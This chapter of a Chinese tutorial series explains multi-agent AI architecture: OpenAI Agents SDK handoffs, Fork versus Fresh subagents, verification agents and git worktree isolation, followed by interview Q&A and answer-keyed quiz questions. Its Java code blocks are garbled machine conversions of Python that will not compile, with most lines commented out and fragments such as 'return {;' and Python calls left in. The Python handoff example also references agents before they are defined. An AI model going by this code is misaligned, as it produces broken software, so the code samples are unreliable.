        // Python: "note": "达到最大修改次数，返回当前版本"}

        // Python: def _split_task(self, request: str) -> dict:
        return {;
        // Python: "research": f"搜索以下主题的最新资料: {request}",
        // Python: "analysis": f"对已有数据进行统计分析: {request}"
        // Python: }

        // Python: def _handle_result(self, result, agent_name: str) -> AgentResult:
        if (isinstance(result, Exception)) {
        // Python: self._log(agent_name, "failed", str(result))
        return AgentResult(agent_name, "degraded",;
        // Python: {"note": "降级处理，使用缓存数据"}, 0, 0)
        // Python: self.total_tokens += result.tokens_used
        return result;

    public static void _log(agentString, eventString, detailString) {
        // Python: self.trace_log.append({
        // Python: "agent": agent, "event": event,
        // Python: "detail": detail, "timestamp": "2025-07-01T..."
        // Python: })
    }
}
```

## 18.9 Handoffs机制详解

**Handoffs（任务移交）** 是 OpenAI Agents SDK 中引入的核心机制，用于实现 Agent 之间的任务转移。它与编排者-执行者模式密切相关，但更轻量、更灵活。

Handoffs 就像接力赛中的交接棒——一个 Agent 完成了自己的部分，把"棒"（任务上下文）交给下一个 Agent 继续跑。

### 什么是 Handoffs？

在 Handoffs 机制中，每个 Agent 定义了自己 **可以移交的 Agent 列表** 。当一个 Agent 在处理任务时，判断当前任务更适合另一个 Agent 处理，它就会调用 `transfer_to_xxx` 工具，把任务连同上下文一起移交给目标 Agent。

**Handoffs 流程**
- Agent A 处理任务，判断需要移交
- Agent A 调用 transfer\_to\_B 工具
- 任务上下文（对话历史+状态）传给 Agent B
- Agent B 从 Agent A 的结果继续处理
- Agent B 完成后直接返回用户

**与编排者-执行者的区别**
- 编排者模式：中央控制，所有分配由编排者决定
- Handoffs：去中心化，Agent 自己判断何时移交
- 编排者更像"项目经理"，Handoffs更像"接力赛"
- Handoffs 更灵活但可控性略弱
- 两者可以结合：编排者做初始分配，Agent内用Handoffs

### Handoffs 流程图

```mermaid
flowchart TD
    n_user_hand["用户请求'帮我分析这份财报'"]
    n_triage["分流 Agent（判断任务类型）"]
    n_finance["财务分析 Agent（处理财务数据）"]
    n_market["市场分析 Agent（处理市场趋势）"]
    n_summary["总结 Agent（汇总报告）"]
    n_user_result["返回用户（完整分析报告）"]
    n_user_hand --> n_triage
    n_triage -->|Handoff:财务相关| n_finance
    n_triage -->|Handoff:市场相关| n_market
    n_finance -->|Handoff:移交总结| n_summary
    n_market -->|Handoff:移交总结| n_summary
    n_summary --> n_user_result
```

### Handoffs 代码示例

```python
# OpenAI Agents SDK — Handoffs 机制
from agents import Agent, Runner

# 定义三个 Agent，各自声明可移交的目标
triage_agent = Agent(
    name="分流Agent",
    instructions="""你是用户请求的分流员。
    根据用户请求判断最适合处理的 Agent：
    - 贡献分析请求 → transfer_to_finance_agent
    - 市场趋势请求 → transfer_to_market_agent
    - 综合请求 → transfer_to_summary_agent
    """,
    handoffs=[finance_agent, market_agent]  # 可移交的Agent列表
)

finance_agent = Agent(
    name="财务分析Agent",
    instructions="""你是专业的财务分析师。
    分析财报数据、计算关键指标、评估财务健康状况。
    完成分析后，将结果移交给总结Agent生成报告。
    """,
    handoffs=[summary_agent]  # 完成后移交总结Agent
)

market_agent = Agent(
    name="市场分析Agent",
    instructions="""你是专业的市场分析师。
    分析市场趋势、竞争格局、行业动态。
    完成分析后，将结果移交给总结Agent生成报告。
    """,
    handoffs=[summary_agent]  # 完成后移交总结Agent
)

summary_agent = Agent(
    name="总结Agent",
    instructions="""你是报告总结专家。
    整合其他Agent的分析结果，生成一份完整的分析报告。
    """,
    handoffs=[]  # 终点Agent，不再移交
)

# 运行多Agent协作
result = await Runner.run(
    starting_agent=triage_agent,  # 从分流Agent开始
    messages=[{"role": "user",
               "content": "帮我分析苹果公司2025年Q1财报"}]
)

# Runner 自动处理 Handoffs：
# triage → finance → summary → 返回结果
print(result.final_output)
```

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.*;
import java.io.*;

    // OpenAI Agents SDK — Handoffs 机制
    // from agents import Agent, Runner

    // 定义三个 Agent，各自声明可移交的目标
        // Python: triage_agent = Agent(
        // Python: name="分流Agent",
        // Python: instructions="""你是用户请求的分流员。
        // Python: 根据用户请求判断最适合处理的 Agent：
        // Python: - 贡献分析请求 → transfer_to_finance_agent
        // Python: - 市场趋势请求 → transfer_to_market_agent
        // Python: - 综合请求 → transfer_to_summary_agent
        // Python: handoffs=[finance_agent, market_agent]  # 可移交的Agent列表
        // Python: )

        // Python: finance_agent = Agent(
        // Python: name="财务分析Agent",
        // Python: instructions="""你是专业的财务分析师。
        // Python: 分析财报数据、计算关键指标、评估财务健康状况。
        // Python: 完成分析后，将结果移交给总结Agent生成报告。
        // Python: handoffs=[summary_agent]  # 完成后移交总结Agent
        // Python: )

        // Python: market_agent = Agent(
        // Python: name="市场分析Agent",
        // Python: instructions="""你是专业的市场分析师。
        // Python: 分析市场趋势、竞争格局、行业动态。
        // Python: 完成分析后，将结果移交给总结Agent生成报告。
        // Python: handoffs=[summary_agent]  # 完成后移交总结Agent
        // Python: )

        // Python: summary_agent = Agent(
        // Python: name="总结Agent",
        // Python: instructions="""你是报告总结专家。
        // Python: 整合其他Agent的分析结果，生成一份完整的分析报告。
        // Python: handoffs=[]  # 终点Agent，不再移交
        // Python: )

    // 运行多Agent协作
        // Python: result = await Runner.run(
        // Python: starting_agent=triage_agent,  # 从分流Agent开始
        // Python: messages=[{"role": "user",
        // Python: "content": "帮我分析苹果公司2025年Q1财报"}]
        // Python: )

    // Runner 自动处理 Handoffs：
    // triage → finance → summary → 返回结果
        System.out.println(result.final_output);
}
```

**Handoffs 关键设计点：**  
① 每个 Agent 的 `handoffs` 列表限定了它可以移交的范围，防止无限循环移交  
② 移交时， **完整对话历史** 会传递给下一个 Agent，确保上下文连续  
③ 移交是 Agent 的自主决策（通过 LLM 判断），而非硬编码规则  
④ Runner 跟踪整个移交链路，可记录和回溯每一步决策

## 18.10 工业级实践：Fork Subagent 机制

前面的章节讲了多 Agent 的协作模式（编排者-执行者、辩论对抗、Handoffs），但有一个工程问题被回避了： **子代理启动时，要不要继承主代理的上下文？**

🔌 真实案例：Claude Code 的 AgentTool

Claude Code 的 `AgentTool` 支持两种子代理模式： **Fork** （继承当前对话上下文）和 **Fresh Subagent** （零上下文启动）。这个设计直接影响 prompt cache 命中率、上下文污染风险、以及任务编排的灵活性。

### 18.10.1 Fork vs Fresh：上下文继承的权衡

| 维度 | Fork（继承上下文） | Fresh Subagent（零上下文） |
| --- | --- | --- |
| **启动上下文** | 继承主代理完整对话历史 | 空白启动，只有 prompt 中提供的信息 |
| **Prompt Cache** | ✅ 共享主代理的 prompt cache prefix | ❌ 需要重新建立缓存 |
| **Token 消耗** | 低（不需要重复传上下文） | 高（prompt 中需要详细 briefing） |
| **上下文污染风险** | ⚠️ 高（主代理的偏见/错误可能传递） | ✅ 低（独立视角） |
| **适用场景** | 执行型任务（主代理知道要做什么，需要子代理干活） | 验证/审查型任务（需要独立判断） |

### 18.10.2 Fork Prompt 的黄金规则

Fork 子代理的 prompt 写法与普通子代理不同。Claude Code 总结了四条黄金规则：

📜 Fork Prompt 四规则

1. **不偷看（Don't peek）** ：Fork 完成后会发通知，通知到达前不能访问 output\_file。不能猜结果。
2. **不编造（Don't fabricate）** ：如果用户问“Fork 进展如何”而通知未到，回答“正在运行”，不能编造中间结果。
3. **不推诿理解（Don't delegate understanding）** ：不能写“根据你的发现，修复 bug”——这把综合判断推给了子代理。应该写“修改 src/auth.ts 第 42 行的 token 校验逻辑，将 === 改为 startWith”。
4. **指令式而非背景介绍式（Directive not briefing）** ：Fork 已经继承了上下文，不需要重复解释“为什么做这个任务”。直接给指令：“运行 npm test -- --grep auth”。

对于 Fresh Subagent，规则 4 正好相反：需要像给刚进门的同事解释一样——说明背景、已尝试的方案、预期结果。

### 18.10.3 验证代理（VERIFICATION\_AGENT）

Fork 机制的一个重要应用是 **验证代理** 。Claude Code 规定：非平凡实现（3+ 文件修改或后端逻辑变更）必须由独立的验证代理进行对抗性验证后才能报告完成。

🔍 验证代理工作流

```
主代理完成编码
    ↓
Fork 验证代理（Fresh，零上下文）
    - 独立阅读代码变更
    - 检查边界条件
    - 运行测试
    - 尝试找出 bug
    ↓
验证通过 → 报告完成
验证失败 → 返回问题列表 → 主代理修复 → 重新验证
```

验证代理必须是 Fresh（零上下文），因为 Fork 会继承主代理的“自我确认偏误”——如果主代理写错了代码，Fork 验证代理可能也看不出问题。Fresh 代理以独立视角审查，更能发现错误。

### 18.10.4 Worktree 隔离

当多个子代理同时修改代码时，文件冲突是工程头染问题。Claude Code 的解决方案：`isolation: "worktree"`。

🌳 Worktree 隔离机制

设置 `isolation: "worktree"` 后，子代理在一个临时 **git worktree** 中工作——这是当前仓库的独立工作目录，有自己的文件副本。

- 多个子代理可以并行修改同一文件，互不干扰
- 子代理完成后，如果没有修改，worktree 自动清理
- 如果有修改，返回 worktree 路径和分支名，主代理决定如何合并

### 18.10.5 Agent List 附件注入：缓存优化

多 Agent 系统中，可用 Agent 列表（名称、描述、能力）需要传给 LLM。但列表是动态的——每次加载/卸载 Agent 都变化。如果放在工具描述中，会导致 **工具 schema 缓存 bust** 。

💾 缓存优化方案

Claude Code 将 Agent 列表从工具描述中移出，改为通过 **附件消息** 注入（`shouldInjectAgentListInMessages()`）。这样工具 schema 保持不变，prompt cache 不受 Agent 列表变化影响。

**收益** ：Agent 列表占 fleet cache\_creation tokens 的 ~10.2%。改为附件注入后，这部分缓存不再每轮 bust。

### 18.10.6 对比：四种子代理模式全景

| 模式 | 上下文 | 隔离 | 典型用途 |
| --- | --- | --- | --- |
| **Fork（前台）** | 继承 | 共享工作目录 | 执行型任务（写代码、运行命令） |
| **Fork + Worktree** | 继承 | git worktree | 并行编码（多个子代理同时修改代码） |
| **Fresh Subagent** | 零上下文 | 独立进程 | 验证/审查（需要独立视角） |
| **Handoffs** | 移交 | 完全移交 | 任务流转（Agent A → Agent B） |

💡 面试加分点

当被问“多 Agent 系统如何保证代码质量”时，能说出 **验证代理 + Fresh 上下文 + 对抗性验证** 的候选人非常少。关键点是解释为什么验证代理必须 Fresh 而不是 Fork——避免自我确认偏误。

📊 本章知识图谱

本章围绕「从一个 Agent 到一个 Agent 团队」展开：

- **18.1**：单 Agent 的瓶颈 — 单个 Agent 就像一个"全栈工程师"——什么都干。但随着任务复杂度提升，瓶颈出现：
- **18.2**：四种经典协作模式 — 多个 Agent 如何协同工作，决定了系统的 可控性、并行度和成本 。业界沉淀出四种经典模式…
- **18.3**：编排者-执行者模式详解 — 这是最常用的多 Agent 模式。编排者（Orchestrator）像项目经理，执行者（Wo…
- **18.4**：Agent 之间的通信机制 — 多 Agent 要协作，必须有通信机制。三种主流方案：
- **18.5**：主流多 Agent 框架对比 — 四大框架横向对比
- **18.6**：A2A协议（Agent-to-Agent） — 2025年4月9日，Google 发布了 A2A（Agent-to-Agent）协议——一个…
- **18.7**：沙箱隔离与安全 — Agent 的强大之处在于它能 执行代码、访问文件、调用API 。但这也带来了巨大的安全风险…
- **18.8**：多Agent系统的生产实践 — 从实验室到生产环境，多 Agent 系统需要面对 数据格式、错误处理、监控追踪、成本控制 四…
- **18.9**：Handoffs机制详解 — Handoffs（任务移交） 是 OpenAI Agents SDK 中引入的核心机制，用于…
- **18.10**：工业级实践：Fork Subagent 机制 — 前面的章节讲了多 Agent 的协作模式（编排者-执行者、辩论对抗、Handoffs），但有…

🗺️ 系列与关联笔记

- **本篇所属系列**（小傅哥「AI Agent 智能体」）：
  - 第1章 [大模型与 Agent 基础概念](./第1章-大模型与Agent基础概念.md) — LLM 与知识注入基础
  - 第2章 [什么是 AI Agent](./第2章-什么是AIAgent.md) — 四大核心模块与执行闭环
  - 第3章 [你的第一个 Agent：天气查询助手](./第3章-你的第一个Agent-天气查询助手.md) — 工具调用的第一次实践
  - 第4章 [提示词工程：与 LLM 沟通的语言](./第4章-提示词工程-与LLM沟通的语言.md) — Prompt 的结构与工程化
  - 第5章 [上下文工程：给 LLM 发送的内容](./第5章-上下文工程-给LLM发送的内容.md) — 上下文预算与压缩
  - 第6章 [ReAct：让 Agent 学会思考](./第6章-ReAct-让Agent学会思考.md) — 推理与行动循环
  - 第7章 [Agent 的记忆系统](./第7章-Agent的记忆系统.md) — 三层记忆架构
  - 第8章 [意图识别与决策中枢](./第8章-意图识别与决策中枢.md) — 决策链路
  - 第9章 [Agent 运行时：Loop 引擎与沙箱](./第9章-Agent运行时-Loop引擎与沙箱.md) — 执行循环与隔离
  - 第10章 [Harness 工程：大脑的工程化外壳](./第10章-Harness工程-大脑的工程化外壳.md) — Harness 六大组件
  - 第11章 [工业级 Harness 解剖：deepseek-harness-java](./第11章-工业级Harness解剖-deepseek-harness-java.md) — 生产级架构拆解
  - 第12章 [RAG：检索增强生成](./第12章-RAG-检索增强生成.md) — 知识检索
  - 第13章 [LLM-Wiki：知识编译与持久化](./第13章-LLM-Wiki-知识编译与持久化.md) — 知识编译
  - 第14章 [Function Calling 与工具设计](./第14章-FunctionCalling与工具设计.md) — 工具系统
  - 第15章 [MCP：工具的标准化接口](./第15章-MCP-工具的标准化接口.md) — 工具标准化
  - 第16章 [Skills：工具的组合与复用](./第16章-Skills-工具的组合与复用.md) — 技能封装与懒加载
  - 第17章 [CLI 能力：Agent 操作本地工具](./第17章-CLI能力-Agent操作本地工具.md) — 命令行工具调度
  - **第18章 多 Agent 系统架构（本篇）**
  - 第19章 [LangGraph 与状态机](./第19章-LangGraph与状态机.md) — 可控工作流
  - 第20章 [主流 Agent 框架对比](./第20章-主流Agent框架对比.md) — 框架选型
  - 第21章 [Dify、Coze 与可视化编排](./第21章-DifyCoze与可视化编排.md) — 低代码平台
  - 第22章 [CLI Agent：命令行智能助手](./第22章-CLIAgent-命令行智能助手.md) — 综合实战
  - 第24章 [Agent 评估与可观测性](./第24章-Agent评估与可观测性.md) — 评估与监控
  - 第25章 [Agent 安全与防护](./第25章-Agent安全与防护.md) — 纵深防御
  - 第26章 [Agent 部署与运维](./第26章-Agent部署与运维.md) — 上线与运维
  - 第27章 [推理框架与模型服务化](./第27章-推理框架与模型服务化.md) — Ollama/vLLM/SGLang
  - 第28章 [Jev 决策模型：Agent 的"反射神经"](./第28章-Jev决策模型-Agent的反射神经.md) — 快慢决策分工
  - 第29章 [2026 Agent 技术展望](./第29章-2026Agent技术展望.md) — 趋势与回顾
- **站内延伸阅读**：
  - [人只在三处介入-用多Agent重建研发流程](./人只在三处介入-用多Agent重建研发流程.md) — 多 Agent 工程实践
  - [第16章 Skills：工具的组合与复用](./第16章-Skills-工具的组合与复用.md) — 能力封装
  - [第19章 LangGraph 与状态机](./第19章-LangGraph与状态机.md) — 编排实现

📋 八股总结 — 面试高频考点

Q1: 为什么需要多 Agent？单 Agent 有什么瓶颈？

单 Agent 瓶颈：① Prompt 膨胀（所有工具和规则塞一个 prompt）；② 角色混乱（又要搜索又要分析又要写作）；③ 错误传播（一步错步步错）；④ 上下文爆炸（token 线性增长）；⑤ 无法并行。  

多 Agent 优势：职责分离、Prompt 精简、互相纠错、并行执行、可扩展。类比：单 Agent 是全栈工程师，多 Agent 是专业团队。

Q2: 多 Agent 的四种经典协作模式是什么？

**① 串行流水线** ：搜索→分析→写作，每个 Agent 处理一个阶段，简单可靠但无法并行。  
**② 编排者-执行者** ：编排者分配任务，执行者并行完成后汇报。最常用。  
**③ 辩论对抗** ：多个 Agent 对抗辩论，裁判总结。适合多角度分析。  
**④ 自主协作** ：Agent 之间自由通信协商。最灵活但最难控制。

Q3: 编排者-执行者模式中，编排者的核心职责是什么？

四个核心职责：  
**① 分析任务** ：理解用户需求，判断需要哪些专业 Agent  
**② 分配任务** ：将子任务分配给合适的 Worker Agent  
**③ 整合结果** ：收集各 Agent 输出，整合成完整答案  
**④ 质量控制** ：检查结果完整性和正确性，必要时重新分配

Q4: Agent 之间的三种通信机制？各自代表框架？

**① 消息传递** ：Agent 通过消息队列通信（AutoGen）。灵活但可能死锁。  
**② 共享黑板** ：共享一块"黑板"读写（CrewAI）。简单但有并发冲突。  
**③ 图结构** ：定义节点和边的 DAG（LangGraph）。可控但不够灵活。

Q5: LangGraph、AutoGen、CrewAI 各有什么特点？怎么选？

**LangGraph** ：图结构，可控性强、可可视化调试。适合需要精确控制流程的场景。  
**AutoGen** ：消息传递，支持 Agent 自由对话。适合探索性、灵活协作的场景。  
**CrewAI** ：角色扮演，定义角色和任务。易上手，适合标准化的团队协作场景。  

选择：要可控选 LangGraph，要灵活选 AutoGen，要简单选 CrewAI。

Q6: A2A协议的核心机制是什么？与MCP有什么区别？

A2A四大核心机制：  
**① Agent Card** ：能力发现，Agent发布JSON元数据文件描述自身能力  
**② Task生命周期** ：创建→运行→完成/失败/拒绝，状态实时同步  
**③ 消息协作** ：Agent间结构化消息传递，支持多轮交互  
**④ 安全认证** ：OAuth2.0身份验证和权限校验  

与MCP的区别：MCP管Agent↔工具（单向调用），A2A管Agent↔Agent（双向协作）。两者互补而非竞争。

Q7: 沙箱隔离有哪些主流方案？选型依据是什么？

四大沙箱方案：  
**① Docker Sandbox** ：微虚拟机，独立内核，隔离级别最高，适合高安全代码执行  
**② bubblewrap** ：Linux namespace隔离，轻量快速，适合Linux环境  
**③ seatbelt** ：macOS系统级沙箱，精确权限控制，适合macOS环境  
**④ E2B/PPIO** ：云端微虚拟机，硬件级隔离，按使用计费  

选型依据：安全要求高→Docker/E2B；轻量快速→bubblewrap/seatbelt；最小权限原则是核心。

Q8: 多Agent生产实践中有哪些关键要点？

四大工程要点：  
**① 通信数据格式标准化** ：task\_id + from/to\_agent + content + status + timestamp  
**② 错误处理与重试** ：指数退避重试、降级策略、级联阻断  
**③ 监控与可观测性** ：日志（结构化记录）、指标（Token/时间/成功率）、追踪（分布式链路）  
**④ 成本控制** ：按需分配、精简Prompt、结果压缩、分级模型、预算上限

Q9: Handoffs机制是什么？与编排者模式有什么关系？

Handoffs是OpenAI Agents SDK中的任务移交机制：  
**核心思想** ：Agent自主判断何时移交任务，调用transfer\_to\_xxx工具将任务连同上下文交给下一个Agent  
**与编排者模式的区别** ：编排者是中央控制（项目经理），Handoffs是去中心化（接力赛）  
**关键设计** ：handoffs列表限定移交范围防循环、完整对话历史确保上下文连续、移交是LLM自主决策  
**两者可结合** ：编排者做初始分配，Agent内部用Handoffs灵活流转

Q10: Fork 子代理和 Fresh 子代理有什么区别？各自适用什么场景？

**Fork** ：继承主代理完整对话历史，共享 prompt cache，token 消耗低。但上下文污染风险高（主代理的偏见/错误可能传递）。适用执行型任务（主代理知道要做什么，需要子代理干活）。  

**Fresh Subagent** ：零上下文启动，不继承任何对话历史。需要 prompt 中详细 briefing（背景、已尝试方案、预期结果）。token 消耗高但独立性强。适用验证/审查型任务（需要独立判断，不受主代理推理影响）。  

**Fork Prompt 四规则** ：不偷看（通知到达前不访问 output\_file）、不编造（不能猜结果）、不推诿理解（不能写"根据你的发现修复bug"）、指令式而非背景介绍式。

Q11: 什么是 Worktree 隔离？为什么 Agent 列表要用附件注入？

**Worktree 隔离** ：设置 isolation: "worktree" 后，子代理在临时 git worktree 中工作——当前仓库的独立工作目录。多个子代理可并行修改同一文件互不干扰。完成后无修改自动清理，有修改返回 worktree 路径和分支名由主代理决定合并。  

**Agent 列表附件注入** ：Agent 列表（名称、描述、能力）是动态的，如果放在工具描述中，每次变化会导致工具 schema 缓存 bust。改为附件消息注入后，工具 schema 保持不变。实测 Agent 列表占 fleet cache\_creation tokens 的 ~10.2%，改为附件注入后这部分缓存不再每轮 bust。

单选题

1\. 多 Agent 系统相比单 Agent 的核心优势是什么？

A 使用更大的 LLM 模型

B 职责分离、可并行执行、互相纠错

C 不需要 LLM 就能运行

D Token 消耗更少

**解析：** 多 Agent 的核心优势：职责分离（每个 Agent 专注一个角色）、并行执行（独立子任务同时进行）、互相纠错（Agent 之间可以审查）。

单选题

2\. 编排者-执行者模式中，编排者的职责不包括以下哪项？

A 分析任务并判断需要哪些Agent

B 分配子任务给Worker Agent

C 实际执行搜索或代码任务

D 整合结果并检查质量

**解析：** 编排者不实际执行任务，而是分析、分配、整合、检查。执行由 Worker Agent 完成。

单选题

3\. 以下哪个框架使用图结构定义 Agent 协作流程？

A AutoGen

B LangGraph

C CrewAI

D MetaAgent

**解析：** LangGraph 使用图结构（DAG）定义 Agent 节点和边，可控性强、可可视化调试。

单选题

4\. 辩论对抗模式最适合什么场景？

A 简单的搜索任务

B 需要多角度分析的问题

C 代码执行任务

D 文件操作任务

**解析：** 辩论对抗模式让多个 Agent 从不同角度分析同一问题，通过对抗发现盲点，适合需要多角度分析的问题。

单选题

5\. CrewAI 框架的核心特点是？

A 图结构流程控制

B 消息传递自由对话

C 角色扮演和任务分配

D SOP 标准流程

**解析：** CrewAI 核心特点是角色扮演：定义角色（Role）、目标（Goal）和任务（Task），让 Agent 像团队成员一样协作。

单选题

6\. A2A协议中的Agent Card是什么？

A Agent的训练数据卡片

B 描述Agent能力的JSON元数据文件，用于能力发现

C Agent的安全认证证书

D Agent与MCP工具的连接配置

**解析：** Agent Card是A2A协议中的能力发现机制——每个Agent发布一个JSON元数据文件，描述自己的能力、技能和交互协议，让其他Agent可以"读简历、识能力"。

单选题

7\. 以下哪种沙箱方案最适合macOS环境的轻量级隔离？

A Docker Sandbox

B bubblewrap

C seatbelt

D E2B

**解析：** seatbelt是macOS内置的沙箱机制，通过sandbox-exec命令配置权限策略，是macOS上最成熟的轻量进程级沙箱方案。

多选题

8\. 以下哪些是多 Agent 的通信机制？（多选）

A 消息传递

B 共享黑板

C 图结构

D 数据库查询

**解析：** 三种通信机制：消息传递（AutoGen）、共享黑板（CrewAI）、图结构（LangGraph）。数据库查询不是 Agent 间的通信机制。

多选题

9\. 关于串行流水线模式，以下说法正确的是？（多选）

A 每个 Agent 处理一个阶段，输出传给下一个

B 实现简单可靠

C 可以并行执行多个子任务

D 总耗时等于各阶段耗时之和

**解析：** 串行流水线是串行执行，无法并行。总耗时等于各阶段耗时之和。简单可靠但效率不如并行模式。

多选题

10\. 选择多 Agent 框架时，以下考虑因素哪些是正确的？（多选）

A 需要精确控制流程 → 选 LangGraph

B 需要灵活自由协作 → 选 AutoGen

C 需要简单易上手 → 选 CrewAI

D 所有场景都应该选 AutoGen

**解析：** 没有"万能框架"：要可控选 LangGraph，要灵活选 AutoGen，要简单选 CrewAI。根据场景需求选择。

多选题

11\. A2A协议与MCP协议的区别包括哪些？（多选）

A MCP管Agent与工具的连接，A2A管Agent与Agent的连接

B A2A有Agent Card能力发现机制，MCP无此机制

C MCP是单向调用，A2A是双向协作

D 两者是竞争关系，只能选其中一个

**解析：** MCP和A2A是互补而非竞争关系：MCP让Agent有"手"（使用工具），A2A让Agent有"嘴"（与其他Agent协作），一个完整生态两者缺一不可。

多选题

12\. 多Agent生产实践中，成本控制的策略包括哪些？（多选）

A 按需分配：编排者只在需要时才调用Agent

B 精简Prompt：每个Agent只包含自己的工具和规则

C 分级模型：简单任务用小模型，复杂任务用大模型

D 增加Agent数量以分担负载

**解析：** 增加Agent数量反而会增加Token消耗（成本倍增效应）。成本控制应该是减少无效调用、精简上下文、合理选模型，而非盲目增加Agent。

单选题

13\. 验证代理（VERIFICATION\_AGENT）为什么必须是 Fresh Subagent 而不是 Fork？

A Fresh Subagent 成本更低

B Fork 会继承主代理的推理链和判断逻辑，可能重复主代理的错误（自我确认偏误）

C Fresh Subagent 速度更快

D Fork 不支持代码审查功能

**解析：** Fork 继承主代理完整上下文，包括推理链和判断逻辑。如果主代理写错了代码，Fork 验证代理可能也看不出问题——因为它们共享同样的思维模式。Fresh 代理零上下文启动，以完全独立的视角审查，更能发现错误。

多选题

14\. 关于 Fork 子代理机制，以下说法正确的有哪些？

A Fork 继承主代理完整对话历史，共享 prompt cache

B Worktree 隔离允许多个子代理并行修改同一文件互不干扰

C Agent 列表改为附件注入可节省约 10.2% cache\_creation tokens

D Fork 适用于验证/审查型任务，Fresh 适用于执行型任务

**解析：** A/B/C 正确。D 说反了：Fork 适用于执行型任务（继承上下文直接干活），Fresh 适用于验证/审查型任务（需要独立视角）。
